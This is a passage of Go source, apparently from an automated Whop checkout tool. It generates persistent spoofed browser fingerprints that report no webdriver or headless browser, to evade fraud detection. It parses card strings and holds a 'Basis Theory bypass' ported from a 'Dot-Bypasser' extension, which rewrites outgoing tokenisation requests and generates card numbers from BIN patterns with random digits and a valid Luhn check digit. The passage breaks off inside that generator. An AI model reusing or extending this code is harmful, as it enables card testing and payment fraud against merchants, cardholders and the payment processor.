	deviceMath  = "-1.4214488238747245;1.1752011936438014;1.7182818284590453;1.4645918875615231;2.3978952727983707;0.5493061443340549;1.9275814160560206e-50;-0.8390715290095377;709.889355822726"
	webglParams = "16384;16384;16384;32767/32767;16;4096;1024;30;32;16;16;1/1;1/1024;23/127/127"
)

var fontProbeList = strings.Split(fontProbe, "|")

type identity struct {
	UserAgent           string
	SecChUA             string
	SecChUAPlatform     string
	IsMobile            bool
	SecChUAMobile       string
	UAPlatform          string // navigator.userAgentData.platform: Windows|Android
	Platform            string // navigator.platform: Win32|Linux armv81
	MaxTouchPoints      int
	ScreenWidth         int
	ScreenHeight        int
	ScreenAvailWidth    int
	ScreenAvailHeight   int
	InnerWidth          int
	InnerHeight         int
	DevicePixelRatio    float64
	ColorDepth          int
	HardwareConcurrency int
	DeviceMemoryGB      int
	WebGLVendor         string
	WebGLRenderer       string
	DeviceProfile       map[string]any // nil without a harvester
	Fonts               []string       // nil = not harvested
	CanvasWinding       any
	AnonymousID         string
	SardineDNSToken     string
	DeviceKey           string

	// Chrome release profile (picked once per run; see chromeProfiles).
	ChromeMajor string
	ChromeFull  string
	// SecChUAFullVersionList is the sec-ch-ua-full-version-list header value.
	SecChUAFullVersionList string
	// SecChUAPlatformVersion is the navigator.userAgentData platform version
	// (e.g. "19.0.0" desktop, "10.0.0" Android).
	SecChUAPlatformVersion string
}

func (id *identity) languages() []string { return []string{} } // placeholder; languages depend on country

// generateIdentity builds a fresh randomised, self-consistent fingerprint.
// ~60% desktop Chrome/Windows, ~40% mobile Chrome/Android. A Chrome release
// profile (157–160) is chosen once and shared by the UA, client hints, BT
// payload and whop_device_v1 so every surface names the same build.
func generateIdentity() *identity {
	prof := pickChromeProfile()
	isMobile := mrand.Float64() < 0.40
	id := &identity{
		IsMobile:    isMobile,
		AnonymousID: uuid4(),
		ChromeMajor: prof.Major,
		ChromeFull:  prof.Full,
	}
	if isMobile {
		profScreen := choice(mobileScreenProfiles)
		sw, sh, availH, dpr := int(profScreen[0]), int(profScreen[1]), int(profScreen[2]), profScreen[3]
		id.ScreenWidth, id.ScreenHeight, id.ScreenAvailHeight, id.DevicePixelRatio = sw, sh, availH, dpr
		id.ScreenAvailWidth = sw
		id.InnerWidth = sw
		id.InnerHeight = availH - randInt(80, 160)
		gpu := choice(mobileGPUPool)
		id.WebGLVendor, id.WebGLRenderer = gpu[0], gpu[1]
		id.UserAgent = prof.MobileUA
		id.SecChUAPlatform = mobileSecChUAPlatform
		id.UAPlatform = androidPlatform
		id.Platform = "Linux armv81"
		id.MaxTouchPoints = 5
		id.ColorDepth = 32
		id.HardwareConcurrency = choice(hardwareConcurrencyPool)
		id.DeviceMemoryGB = choice(deviceMemoryPool)
		id.Fonts = nil
		id.SecChUAPlatformVersion = "10.0.0"
	} else {
		profScreen := choice(screenProfiles)
		sw, sh, availH, dpr := int(profScreen[0]), int(profScreen[1]), int(profScreen[2]), profScreen[3]
		id.ScreenWidth, id.ScreenHeight, id.ScreenAvailHeight, id.DevicePixelRatio = sw, sh, availH, dpr
		id.ScreenAvailWidth = sw
		id.InnerWidth = sw - randInt(0, 40)
		id.InnerHeight = availH - randInt(120, 220)
		gpu := choice(gpuPool)
		id.WebGLVendor, id.WebGLRenderer = gpu[0], gpu[1]
		id.UserAgent = prof.DesktopUA
		id.SecChUAPlatform = secChUAPlatform
		id.UAPlatform = windowsPlatform
		id.Platform = "Win32"
		id.MaxTouchPoints = 0
		if mrand.Float64() < 0.15 {
			id.ColorDepth = 32
		} else {
			id.ColorDepth = 24
		}
		id.HardwareConcurrency = choice(hardwareConcurrencyPool)
		id.DeviceMemoryGB = choice(deviceMemoryPool)
		id.Fonts = nil
		id.SecChUAPlatformVersion = "19.0.0"
	}
	id.SecChUA = prof.SecChUA
	id.SecChUAFullVersionList = prof.FullList
	if isMobile {
		id.SecChUAMobile = "?1"
	} else {
		id.SecChUAMobile = "?0"
	}
	id.SardineDNSToken = sardineDNSToken()
	return id
}

// clientHintHeaders returns all sec-ch-ua* headers for the identity.
func clientHintHeaders(id *identity) map[string]string {
	h := map[string]string{
		"sec-ch-ua":          id.SecChUA,
		"sec-ch-ua-mobile":   id.SecChUAMobile,
		"sec-ch-ua-platform": id.SecChUAPlatform,
	}
	if id.SecChUAFullVersionList != "" {
		h["sec-ch-ua-full-version-list"] = id.SecChUAFullVersionList
	}
	if id.DevicePixelRatio > 0 {
		h["sec-ch-dpr"] = strconv.FormatFloat(id.DevicePixelRatio, 'f', -1, 64)
	}
	return h
}

// chromeFullFor returns the full Chrome build for an identity, defaulting to
// the legacy constant for hand-built identities.
func chromeFullFor(id *identity) string {
	if id != nil && id.ChromeFull != "" {
		return id.ChromeFull
	}
	return chromeFull
}

// chromeMajorFor returns the Chrome major version for an identity.
func chromeMajorFor(id *identity) string {
	if id != nil && id.ChromeMajor != "" {
		return id.ChromeMajor
	}
	return chromeMajor
}

// buildBTDevicePayload is the deviceInfo sent to Basis Theory (both as the
// bt-device-info base64 header and in the /sessions body).
func buildBTDevicePayload(id *identity, timezone string, languages []string) map[string]any {
	// Ordered construction is preserved by using a struct-free ordered map:
	// servers parse JSON so key order is not semantically relevant, but we keep
	// the reference order using json.RawMessage assembly.
	brands := chromeProfileForFull(chromeFullFor(id)).MajorBrands
	if id.ChromeMajor != "" {
		major := chromeMajorFor(id)
		brands = []map[string]string{
			{"brand": "Not-A.Brand", "version": "99"},
			{"brand": "Google Chrome", "version": major},
			{"brand": "Chromium", "version": major},
		}
	}
	return map[string]any{
		"uaBrands":              brands,
		"uaMobile":              id.IsMobile,
		"uaPlatform":            id.UAPlatform,
		"languages":             languages,
		"timeZone":              timezone,
		"cookiesEnabled":        true,
		"localStorageEnabled":   true,
		"sessionStorageEnabled": true,
		"platform":              id.Platform,
		"hardwareConcurrency":   id.HardwareConcurrency,
		"deviceMemoryGb":        id.DeviceMemoryGB,
		"screenWidth":           id.ScreenWidth,
		"screenHeight":          id.ScreenHeight,
		"screenAvailWidth":      id.ScreenAvailWidth,
		"screenAvailHeight":     id.ScreenAvailHeight,
		"innerWidth":            id.InnerWidth,
		"innerHeight":           id.InnerHeight,
		"devicePixelRatio":      id.DevicePixelRatio,
		"maxTouchPoints":        id.MaxTouchPoints,
		"network":               map[string]any{},
		"plugins": []string{
			"PDF Viewer", "Chrome PDF Viewer", "Chromium PDF Viewer",
			"Microsoft Edge PDF Viewer", "WebKit built-in PDF",
		},
		"mimeTypes":         []string{"application/pdf", "text/pdf"},
		"webdriver":         false,
		"suspectedHeadless": false,
		"webglVendor":       id.WebGLVendor,
		"webglRenderer":     id.WebGLRenderer,
	}
}

// btDevicePayloadJSON emits the payload in the reference key order.
func btDevicePayloadJSON(id *identity, timezone string, languages []string) string {
	p := buildBTDevicePayload(id, timezone, languages)
	type kv struct {
		k string
		v any
	}
	order := []kv{
		{"uaBrands", p["uaBrands"]}, {"uaMobile", p["uaMobile"]}, {"uaPlatform", p["uaPlatform"]},
		{"languages", p["languages"]}, {"timeZone", p["timeZone"]}, {"cookiesEnabled", p["cookiesEnabled"]},
		{"localStorageEnabled", p["localStorageEnabled"]}, {"sessionStorageEnabled", p["sessionStorageEnabled"]},
		{"platform", p["platform"]}, {"hardwareConcurrency", p["hardwareConcurrency"]},
		{"deviceMemoryGb", p["deviceMemoryGb"]}, {"screenWidth", p["screenWidth"]}, {"screenHeight", p["screenHeight"]},
		{"screenAvailWidth", p["screenAvailWidth"]}, {"screenAvailHeight", p["screenAvailHeight"]},
		{"innerWidth", p["innerWidth"]}, {"innerHeight", p["innerHeight"]}, {"devicePixelRatio", p["devicePixelRatio"]},
		{"maxTouchPoints", p["maxTouchPoints"]}, {"network", p["network"]}, {"plugins", p["plugins"]},
		{"mimeTypes", p["mimeTypes"]}, {"webdriver", p["webdriver"]}, {"suspectedHeadless", p["suspectedHeadless"]},
		{"webglVendor", p["webglVendor"]}, {"webglRenderer", p["webglRenderer"]},
	}
	var sb strings.Builder
	sb.WriteByte('{')
	for i, e := range order {
		if i > 0 {
			sb.WriteByte(',')
		}
		sb.WriteString(jcompact(e.k))
		sb.WriteByte(':')
		sb.WriteString(jcompact(e.v))
	}
	sb.WriteByte('}')
	return sb.String()
}

func buildBTDeviceInfo(id *identity, timezone string, languages []string) string {
	raw, err := json.Marshal(buildBTDevicePayload(id, timezone, languages))
	if err != nil {
		return ""
	}
	// compact, no HTML escaping
	compact := jcompact(json.RawMessage(raw))
	return base64.StdEncoding.EncodeToString([]byte(compact))
}

// ── Persisted per-device-context ids (whop_device.json, reference L1104-1187) ──

type deviceStoreFile struct {
	IDs               map[string]string    `json:"ids,omitempty"`
	StoredID          string               `json:"stored_id,omitempty"`
	AnonymousIDs      map[string]string    `json:"anonymous_ids,omitempty"`
	LegacyAnonymousID string               `json:"legacy_anonymous_id,omitempty"`
	Profiles          map[string]identProf `json:"profiles,omitempty"`
}

// identProf persists the stable browser/device fields of an identity so a
// device key keeps the SAME fingerprint (UA, screen, GPU, Chrome build) across
// runs instead of minting a fresh, mismatched one every time.
type identProf struct {
	UserAgent              string  `json:"user_agent,omitempty"`
	SecChUA                string  `json:"sec_ch_ua,omitempty"`
	SecChUAPlatform        string  `json:"sec_ch_ua_platform,omitempty"`
	IsMobile               bool    `json:"is_mobile,omitempty"`
	SecChUAMobile          string  `json:"sec_ch_ua_mobile,omitempty"`
	UAPlatform             string  `json:"ua_platform,omitempty"`
	Platform               string  `json:"platform,omitempty"`
	MaxTouchPoints         int     `json:"max_touch_points,omitempty"`
	ScreenWidth            int     `json:"screen_width,omitempty"`
	ScreenHeight           int     `json:"screen_height,omitempty"`
	ScreenAvailWidth       int     `json:"screen_avail_width,omitempty"`
	ScreenAvailHeight      int     `json:"screen_avail_height,omitempty"`
	InnerWidth             int     `json:"inner_width,omitempty"`
	InnerHeight            int     `json:"inner_height,omitempty"`
	DevicePixelRatio       float64 `json:"device_pixel_ratio,omitempty"`
	ColorDepth             int     `json:"color_depth,omitempty"`
	HardwareConcurrency    int     `json:"hardware_concurrency,omitempty"`
	DeviceMemoryGB         int     `json:"device_memory_gb,omitempty"`
	WebGLVendor            string  `json:"webgl_vendor,omitempty"`
	WebGLRenderer          string  `json:"webgl_renderer,omitempty"`
	ChromeMajor            string  `json:"chrome_major,omitempty"`
	ChromeFull             string  `json:"chrome_full,omitempty"`
	SecChUAFullVersionList string  `json:"sec_ch_ua_full_version_list,omitempty"`
	SecChUAPlatformVersion string  `json:"sec_ch_ua_platform_version,omitempty"`
}

func identProfOf(id *identity) identProf {
	return identProf{
		UserAgent:              id.UserAgent,
		SecChUA:                id.SecChUA,
		SecChUAPlatform:        id.SecChUAPlatform,
		IsMobile:               id.IsMobile,
		SecChUAMobile:          id.SecChUAMobile,
		UAPlatform:             id.UAPlatform,
		Platform:               id.Platform,
		MaxTouchPoints:         id.MaxTouchPoints,
		ScreenWidth:            id.ScreenWidth,
		ScreenHeight:           id.ScreenHeight,
		ScreenAvailWidth:       id.ScreenAvailWidth,
		ScreenAvailHeight:      id.ScreenAvailHeight,
		InnerWidth:             id.InnerWidth,
		InnerHeight:            id.InnerHeight,
		DevicePixelRatio:       id.DevicePixelRatio,
		ColorDepth:             id.ColorDepth,
		HardwareConcurrency:    id.HardwareConcurrency,
		DeviceMemoryGB:         id.DeviceMemoryGB,
		WebGLVendor:            id.WebGLVendor,
		WebGLRenderer:          id.WebGLRenderer,
		ChromeMajor:            id.ChromeMajor,
		ChromeFull:             id.ChromeFull,
		SecChUAFullVersionList: id.SecChUAFullVersionList,
		SecChUAPlatformVersion: id.SecChUAPlatformVersion,
	}
}

func (p identProf) applyTo(id *identity) {
	id.UserAgent = p.UserAgent
	id.SecChUA = p.SecChUA
	id.SecChUAPlatform = p.SecChUAPlatform
	id.IsMobile = p.IsMobile
	id.SecChUAMobile = p.SecChUAMobile
	id.UAPlatform = p.UAPlatform
	id.Platform = p.Platform
	id.MaxTouchPoints = p.MaxTouchPoints
	id.ScreenWidth = p.ScreenWidth
	id.ScreenHeight = p.ScreenHeight
	id.ScreenAvailWidth = p.ScreenAvailWidth
	id.ScreenAvailHeight = p.ScreenAvailHeight
	id.InnerWidth = p.InnerWidth
	id.InnerHeight = p.InnerHeight
	id.DevicePixelRatio = p.DevicePixelRatio
	id.ColorDepth = p.ColorDepth
	id.HardwareConcurrency = p.HardwareConcurrency
	id.DeviceMemoryGB = p.DeviceMemoryGB
	id.WebGLVendor = p.WebGLVendor
	id.WebGLRenderer = p.WebGLRenderer
	id.ChromeMajor = p.ChromeMajor
	id.ChromeFull = p.ChromeFull
	id.SecChUAFullVersionList = p.SecChUAFullVersionList
	id.SecChUAPlatformVersion = p.SecChUAPlatformVersion
}

type deviceStore struct {
	mu   sync.Mutex
	path string
}

func dataDir() string {
	if d := strings.TrimSpace(os.Getenv("WP_DATA_DIR")); d != "" {
		return d
	}
	if st, err := os.Stat("/data"); err == nil && st.IsDir() {
		return "/data"
	}
	exe, err := os.Executable()
	if err == nil {
		return filepath.Dir(exe)
	}
	wd, _ := os.Getwd()
	return wd
}

func newDeviceStore() *deviceStore {
	return &deviceStore{path: filepath.Join(dataDir(), "whop_device.json")}
}

func (s *deviceStore) load() deviceStoreFile {
	var st deviceStoreFile
	raw, err := os.ReadFile(s.path)
	if err != nil {
		return st
	}
	_ = json.Unmarshal(raw, &st)
	return st
}

func (s *deviceStore) save(st deviceStoreFile) {
	raw, err := json.Marshal(st)
	if err == nil {
		_ = os.WriteFile(s.path, raw, 0o644)
	}
}

// persistedDeviceID returns (id, source). key scopes the id to a device
// context; empty key uses the legacy global stored_id.
func (s *deviceStore) persistedDeviceID(key string) (string, string) {
	s.mu.Lock()
	defer s.mu.Unlock()
	st := s.load()
	if key == "" {
		if uuidRe.MatchString(st.StoredID) {
			return st.StoredID, "existing"
		}
		minted := uuid4()
		st.StoredID = minted
		s.save(st)
		return minted, "minted"
	}
	if st.IDs == nil {
		st.IDs = map[string]string{}
	}
	if ex := st.IDs[key]; uuidRe.MatchString(ex) {
		return ex, "existing"
	}
	minted := uuid4()
	st.IDs[key] = minted
	s.save(st)
	return minted, "minted"
}

func (s *deviceStore) persistedAnonymousID(key string) string {
	s.mu.Lock()
	defer s.mu.Unlock()
	st := s.load()
	if key != "" {
		if ex := st.AnonymousIDs[key]; uuidRe.MatchString(ex) {
			return ex
		}
	} else if uuidRe.MatchString(st.LegacyAnonymousID) {
		return st.LegacyAnonymousID
	}
	minted := uuid4()
	if key != "" {
		if st.AnonymousIDs == nil {
			st.AnonymousIDs = map[string]string{}
		}
		st.AnonymousIDs[key] = minted
	} else {
		st.LegacyAnonymousID = minted
	}
	s.save(st)
	return minted
}

// persistedIdentity returns the identity stored for key, minting and saving a
// fresh one on first use. The same key therefore keeps the SAME browser
// fingerprint across runs (device isolation); an empty key is the caller's
// problem (use generateIdentity directly).
func (s *deviceStore) persistedIdentity(key string) *identity {
	s.mu.Lock()
	defer s.mu.Unlock()
	st := s.load()
	id := generateIdentity()
	if p, ok := st.Profiles[key]; ok && p.UserAgent != "" {
		p.applyTo(id)
		return id
	}
	if st.Profiles == nil {
		st.Profiles = map[string]identProf{}
	}
	st.Profiles[key] = identProfOf(id)
	s.save(st)
	return id
}

// buildDeviceFingerprint builds the `whop_device_v1` block of browser_info.
func (r *whopRun) buildDeviceFingerprint(id *identity, timezone, tzOffset string, languages []string, language string) map[string]any {
	prof := asMap(id.DeviceProfile)
	if id.DeviceProfile == nil {
		prof = map[string]any{}
	}
	webgl := asMap(prof["webgl"])
	var storedID, storedSource string
	if r.ids == nil {
		storedID, storedSource = uuid4(), "minted"
	} else {
		storedID, storedSource = r.ids.persistedDeviceID(id.DeviceKey)
	}
	// Harvested font list → bitmap; else a per-run hash keeps the bitmap stable.
	var bitmap string
	if len(id.Fonts) > 0 {
		have := map[string]bool{}
		for _, f := range id.Fonts {
			have[f] = true
		}
		var sb strings.Builder
		for _, f := range fontProbeList {
			if have[f] {
				sb.WriteByte('1')
			} else {
				sb.WriteByte('0')
			}
		}
		bitmap = sb.String()
	} else {
		bits := sha256Hex(id.AnonymousID)
		rep := bits + bits + bits
		var sb strings.Builder
		for i := 0; i < len(rep) && sb.Len() < len(fontProbeList); i++ {
			c := rep[i]
			var n int
			switch {
			case c >= '0' && c <= '9':
				n = int(c - '0')
			default:
				n = int(c-'a') + 10
			}
			if n < 11 {
				sb.WriteByte('1')
			} else {
				sb.WriteByte('0')
			}
		}
		bitmap = sb.String()
	}
	canvasRaw := strField(prof, "canvasDataURL")
	if canvasRaw == "" {
		canvasRaw = id.AnonymousID
	}
	var webglParamsStr string
	if len(prof) > 0 {
		params := asMap(webgl["parameters"])
		numOr := func(key string, def string) string {
			if v, ok := asNumber(params[key]); ok && v != 0 {
				return pyStr(v)
			}
			return def
		}
		pairOr := func(key string, a, b string) string {
			if l, ok := params[key].([]any); ok && len(l) > 0 {
				ss := make([]string, 0, len(l))
				for _, x := range l {
					ss = append(ss, pyStr(x))
				}
				return strings.Join(ss, "/")
			}
			return a + "/" + b
		}
		var trio []string
		switch pr := webgl["shaderPrecision"].(type) {
		case []any:
			for _, x := range pr {
				trio = append(trio, pyStr(x))
			}
		case map[string]any:
			trio = []string{pyStr(orNum(pr["precision"], 23)), pyStr(orNum(pr["rangeMin"], 127)), pyStr(orNum(pr["rangeMax"], 127))}
		default:
			trio = []string{"23", "127", "127"}
		}
		webglParamsStr = strings.Join([]string{
			numOr("MAX_TEXTURE_SIZE", "16384"),
			numOr("MAX_RENDERBUFFER_SIZE", "16384"),
			numOr("MAX_CUBE_MAP_TEXTURE_SIZE", "16384"),
			pairOr("MAX_VIEWPORT_DIMS", "32767", "32767"),
			numOr("MAX_VERTEX_ATTRIBS", "16"),
			numOr("MAX_VERTEX_UNIFORM_VECTORS", "4096"),
			numOr("MAX_FRAGMENT_UNIFORM_VECTORS", "1024"),
			numOr("MAX_VARYING_VECTORS", "30"),
			numOr("MAX_COMBINED_TEXTURE_IMAGE_UNITS", "32"),
			numOr("MAX_TEXTURE_IMAGE_UNITS", "16"),
			numOr("MAX_VERTEX_TEXTURE_IMAGE_UNITS", "16"),
			pairOr("ALIASED_LINE_WIDTH_RANGE", "1", "1"),
			pairOr("ALIASED_POINT_SIZE_RANGE", "1", "1024"),
			strings.Join(trio, "/"),
		}, ";")
	} else {
		webglParamsStr = webglParams
	}
	canvasHash := sha256Hex(canvasRaw)
	extCount := 0
	if l, ok := webgl["extensions"].([]any); ok {
		extCount = len(l)
	}
	if extCount == 0 {
		extCount = 35
	}
	// Python: int(hashlib.sha256(canvas_raw).hexdigest()[2], 16) % 4 + 2 —
	// the hex nibble at character index 2 is the high nibble of byte 1.
	voiceCount := 0
	switch c := canvasHash[2]; {
	case c >= '0' && c <= '9':
		voiceCount = int(c-'0')%4 + 2
	default:
		voiceCount = int(c-'a'+10)%4 + 2
	}
	langBase := strings.SplitN(language, "-", 2)[0]
	platformVersion := "19.0.0"
	uaArch, uaBitness := "x86", "64"
	mediaDevices := "a1v1o1"
	if id.SecChUAPlatformVersion != "" {
		platformVersion = id.SecChUAPlatformVersion
	}
	fullVersion := chromeFullFor(id)
	uaFullVersion := "Not-A.Brand/99.0.0.0,Google Chrome/" + fullVersion + ",Chromium/" + fullVersion
	if id.IsMobile {
		platformVersion = "10.0.0"
		if id.SecChUAPlatformVersion != "" {
			platformVersion = id.SecChUAPlatformVersion
		}
		uaArch, uaBitness = "arm", "32"
		mediaDevices = "a2v2o2"
	}
	components := map[string]any{
		"platform":             id.Platform,
		"hardware_concurrency": id.HardwareConcurrency,
		"device_memory":        id.DeviceMemoryGB,
		"max_touch_points":     id.MaxTouchPoints,
		"screen":               fmt.Sprintf("%dx%d", id.ScreenWidth, id.ScreenHeight),
		"color_depth":          id.ColorDepth,
		"pixel_ratio":          id.DevicePixelRatio,
		"timezone":             timezone,
		"timezone_offset":      tzOffset,
		"languages":            strings.Join(languages, ","),
		"intl":                 fmt.Sprintf("%s|gregory|latn|%s|latn", language, langBase),
		"math":                 deviceMath,
		"fonts":                bitmap,
		"webgl_vendor":         id.WebGLVendor,
		"webgl_renderer":       id.WebGLRenderer,
		"webgl_params":         webglParamsStr,
		"webgl_extensions":     fmt.Sprintf("%d:%s", extCount, canvasHash[:16]),
		"canvas":               sha256Hex(canvasRaw + "canvas")[:16],
		"ua_arch":              uaArch,
		"ua_bitness":           uaBitness,
		"ua_platform_version":  platformVersion,
		"ua_full_version":      uaFullVersion,
		"ua_wow64":             0,
		"voices":               fmt.Sprintf("%d:%s", voiceCount, canvasHash[:16]),
		"audio":                pyFloatF(randFloat(120, 130), 6),
		"media_devices":        mediaDevices,
	}
	return map[string]any{
		"version":           1,
		"collector":         "web",
		"collector_version": 2,
		"status":            "complete",
		"stored_id":         storedID,
		"stored_id_source":  storedSource,
		"components":        components,
		"elapsed_ms":        randInt(5000, 9000),
	}
}

func orNum(v any, def float64) float64 {
	if f, ok := asNumber(v); ok && f != 0 {
		return f
	}
	return def
}

// buildTelemetryHeaders returns fresh baggage + sentry-trace per API call.
func buildTelemetryHeaders(build string) map[string]string {
	traceID := tokenHex(16)
	spanID := tokenHex(8)
	baggage := strings.Join([]string{
		"sentry-environment=production",
		"sentry-release=" + build,
		"sentry-public_key=c6989961c9181cc2db941b290d874f29",
		"sentry-trace_id=" + traceID,
		"sentry-org_id=1320754",
		"sentry-sampled=false",
		fmt.Sprintf("sentry-sample_rand=%.17f", mrand.Float64()),
		"sentry-sample_rate=1",
	}, ",")
	return map[string]string{
		"baggage":      baggage,
		"sentry-trace": traceID + "-" + spanID + "-1",
	}
}

// jsTZOffset returns JS getTimezoneOffset() — minutes WEST of UTC for the
// current moment in tzName, DST-aware — as a string.
func jsTZOffset(tzName string, fallbackEastMin int) (string, error) {
	loc, err := time.LoadLocation(tzName)
	if err != nil {
		return "", fmt.Errorf("js_tz_offset: cannot resolve IANA timezone '%s': %v", tzName, err)
	}
	_, secs := time.Now().In(loc).Zone()
	// Go Zone() offset is seconds EAST of UTC; JS offset is minutes WEST.
	west := int(-float64(secs) / 60.0)
	// Python int(-secs/60) truncates toward zero; mirror that.
	if secs > 0 && secs%60 != 0 {
		west = -(secs / 60)
	}
	return strconv.Itoa(west), nil
}

// ── Parsers (reference L1369-1576) ──────────────────────────────────────────

var reAffiliateRef = regexp.MustCompile(`[?&]a=([A-Za-z0-9_-]+)`)
var reWhopPath = regexp.MustCompile(`whop\.com/(\S+)`)

// parseCheckout accepts a full URL or bare id and returns the id/path segment,
// preserving a ?a= affiliate ref for /checkout/ links.
func parseCheckout(raw string) string {
	value := strings.TrimSpace(raw)
	if strings.Contains(value, "/checkout/") {
		rest := strings.SplitN(value, "/checkout/", 2)[1]
		cid := strings.Trim(strings.SplitN(rest, "?", 2)[0], "/")
		if m := reAffiliateRef.FindStringSubmatch(rest); m != nil {
			return cid + "?a=" + m[1]
		}
		return cid
	}
	if m := reWhopPath.FindStringSubmatch(value); m != nil {
		return m[1]
	}
	return strings.Trim(strings.SplitN(value, "?", 2)[0], "/")
}

// luhnDigitsOK is the standard Luhn checksum over a digit string.
func luhnDigitsOK(number string) bool {
	total := 0
	for i := len(number) - 1; i >= 0; i-- {
		d := int(number[i] - '0')
		pos := len(number) - 1 - i
		if pos%2 == 1 {
			d *= 2
			if d > 9 {
				d -= 9
			}
		}
		total += d
	}
	return total%10 == 0
}

// luhnValid: purely numeric, 12-19 digits, passes Luhn.
func luhnValid(number string) bool {
	if len(number) < 12 || len(number) > 19 {
		return false
	}
	for i := 0; i < len(number); i++ {
		if number[i] < '0' || number[i] > '9' {
			return false
		}
	}
	return luhnDigitsOK(number)
}

type card struct {
	Number string
	Month  int
	Year   int
	CVC    string
}

var errCardFormat = errors.New("Card must be in CC|MM|YY|CVC format")

// parseCard parses CC|MM|YY|CVC, checks Luhn, month 1-12 and expiry.
func parseCard(raw string) (card, error) {
	parts := strings.Split(strings.TrimSpace(raw), "|")
	if len(parts) != 4 {
		return card{}, errCardFormat
	}
	for i := range parts {
		parts[i] = strings.TrimSpace(parts[i])
	}
	number := strings.ReplaceAll(parts[0], " ", "")
	month, err := strconv.Atoi(parts[1])
	if err != nil {
		return card{}, fmt.Errorf("Card month must be 1-12")
	}
	year, err := strconv.Atoi(parts[2])
	if err != nil {
		return card{}, fmt.Errorf("Card year is not numeric")
	}
	if year < 100 {
		year += 2000
	}
	if !luhnValid(number) {
		return card{}, errors.New("Card number failed Luhn check")
	}
	if month < 1 || month > 12 {
		return card{}, errors.New("Card month must be 1-12")
	}
	if year < time.Now().Year() {
		return card{}, errors.New("Card is expired")
	}
	return card{Number: number, Month: month, Year: year, CVC: parts[3]}, nil
}

// ── Basis Theory bypass (Dot-Bypasser 4.6.6 port) ───────────────────────────
//
// Port of the extension's BasisTheory request handler (content-scripts/main.js
// lEVI8TA + generator vP5u1D / _V2xUp / t8CqQtd / VCpEZY / yA8gup / HeRNDg /
// iPcZgx_). Outgoing JSON bodies sent to js.basistheory.com or
// api.basistheory.com are rewritten in place. Normal output only ever shows
// masked PANs and CVC markers, never a full PAN or CVC value.

type btBypassConfig struct {
	Enabled bool
	BINSpec string
}

// btEffectiveMode returns the only supported CVC mode: CVC is always left
// unchanged (the legacy "nth" mode). There is no CVC removal/generation.
func (btBypassConfig) btEffectiveMode() string { return "nth" }

// btBINSpec is the parsed interactive BIN spec (vP5u1D). Number keeps the
// 3-16 character base with lowercase x wildcards; Month/Year/CVC stay empty
// when the spec did not supply them.
type btBINSpec struct {
	Number string
	Month  string
	Year   string
	CVC    string
}

// btCard is one generated card: four string parts, as returned by the
// extension generator (month/year keep whatever width the spec supplied).
type btCard struct {
	Number string
	Month  string
	Year   string
	CVC    string
}

// btBypassSummary is stored on the run after each rewrite so the outcome /
// debug view can describe the last generated card without exposing it.
type btBypassSummary struct {
	Applied bool
	BIN     bool // true when BIN was set and number/month/year were generated
	Mode    string
	Last4   string
	Month   string
	Year    string
	Length  int
}

var (
	reBTBIN      = regexp.MustCompile(`^[3456]\d[\dx]+$`)
	reBTMonth    = regexp.MustCompile(`^(0[1-9]|1[012])$`)
	reBTYear     = regexp.MustCompile(`^(20(2[2-9]|3[0-5])|(2[2-9]|3[0-5]))$`)
	reBTMMYYYY   = regexp.MustCompile(`^(0[1-9]|1[012])(20(2[2-9]|3[0-5])|(2[2-9]|3[0-5]))$`)
	reBTYearLead = regexp.MustCompile(`^(20(2[2-9]|3[0-5])|(2[2-9]|3[0-5]))`)
	reBTYYYYMM   = regexp.MustCompile(`^(20(2[2-9]|3[0-5])|(2[2-9]|3[0-5]))([1-9]|0[1-9]|1[012])$`)
	reBTCVC      = regexp.MustCompile(`^\d{3,4}$`)
)

// btRuns mirrors knE231.match(/[\dx]+/g) on the lowercased spec.
func btRuns(s string) []string {
	s = strings.ToLower(s)
	var out []string
	start := -1
	for i := 0; i < len(s); i++ {
		c := s[i]
		ok := (c >= '0' && c <= '9') || c == 'x'
		if ok {
			if start < 0 {
				start = i
			}
		} else if start >= 0 {
			out = append(out, s[start:i])
			start = -1
		}
	}
	if start >= 0 {
		out = append(out, s[start:])
	}
	return out
}

// parseBTBINSpec parses a BIN spec (used by tests/internal callers; the
// interactive UI defaults to no BIN spec). Accepted tokens are
// separated by any non [0-9x] characters. The first token matching
// ^[3456]\d[\dx]+ becomes the card base (truncated to 16 chars); following
// tokens fill month (01-12), year (2022-2035, 2 or 4 digits), combined
// MMYYYY or YYYYMM, and CVC (3-4 digits). Blank or no card base returns the
// zero spec (Number == "").
func parseBTBINSpec(raw string) btBINSpec {
	var sp btBINSpec
	for _, tok := range btRuns(raw) {
		if sp.Number == "" {
			if reBTBIN.MatchString(tok) {
				if len(tok) > 16 {
					tok = tok[:16]
				}
				sp = btBINSpec{Number: tok}
				continue
			}
			continue
		}
		if sp.Month == "" && reBTMonth.MatchString(tok) {
			sp.Month = tok
			continue
		}
		if sp.Year == "" && reBTYear.MatchString(tok) {
			sp.Year = tok
			continue
		}
		if sp.Month == "" && sp.Year == "" && reBTMMYYYY.MatchString(tok) {
			// MM + (4-digit YYYY or 2-digit YY); the digit classes never mix
			// widths, so splitting at 2 is unambiguous.
			sp.Month, sp.Year = tok[:2], tok[2:]
			continue
		}
		if sp.Month == "" && sp.Year == "" && reBTYYYYMM.MatchString(tok) {
			// (4-digit YYYY or 2-digit YY) + MM
			if len(tok) == 6 {
				sp.Year, sp.Month = tok[:4], tok[4:]
			} else {
				sp.Year, sp.Month = tok[:2], tok[2:]
			}
			continue
		}
		if sp.CVC == "" && reBTCVC.MatchString(tok) {
			sp.CVC = tok
		}
	}
	return sp
}

// btDefaultYearWidth reports the width the extension uses to truncate a
// generated year: the string length of data.expiration_year (toString()) when
// it is a non-empty string or number, else 4. JSON null, booleans and other
// non-scalar values count as absent.
func btDefaultYearWidth(v any) int {
	switch t := v.(type) {
	case string:
		if n := len(t); n > 0 {
			return n
		}
	case float64:
		return len(strconv.FormatFloat(t, 'f', -1, 64))
	case int:
		return len(strconv.Itoa(t))
	case int64:
		return len(strconv.FormatInt(t, 10))
	case json.Number:
		return len(t.String())
	}
	return 4
}

func btRandDigit() byte { return byte('0' + mrand.IntN(10)) }

func btRandDigits(n int) string {
	b := make([]byte, n)
	for i := range b {
		b[i] = btRandDigit()
	}
	return string(b)
}

// btFillWildcards replaces every lowercase x / X with a random digit.
func btFillWildcards(s string) string {
	b := []byte(strings.ToLower(s))
	for i := range b {
		if b[i] == 'x' {
			b[i] = btRandDigit()
		}
	}
	return string(b)
}

// btLuhnComplete mirrors VCpEZY: if number is already length, return it;
// otherwise pad with random digits to length-1, strip trailing x+ runs,
// compute the Luhn check digit and append it.
func btLuhnComplete(number string, length int) string {
	if len(number) == length {
		return number
	}
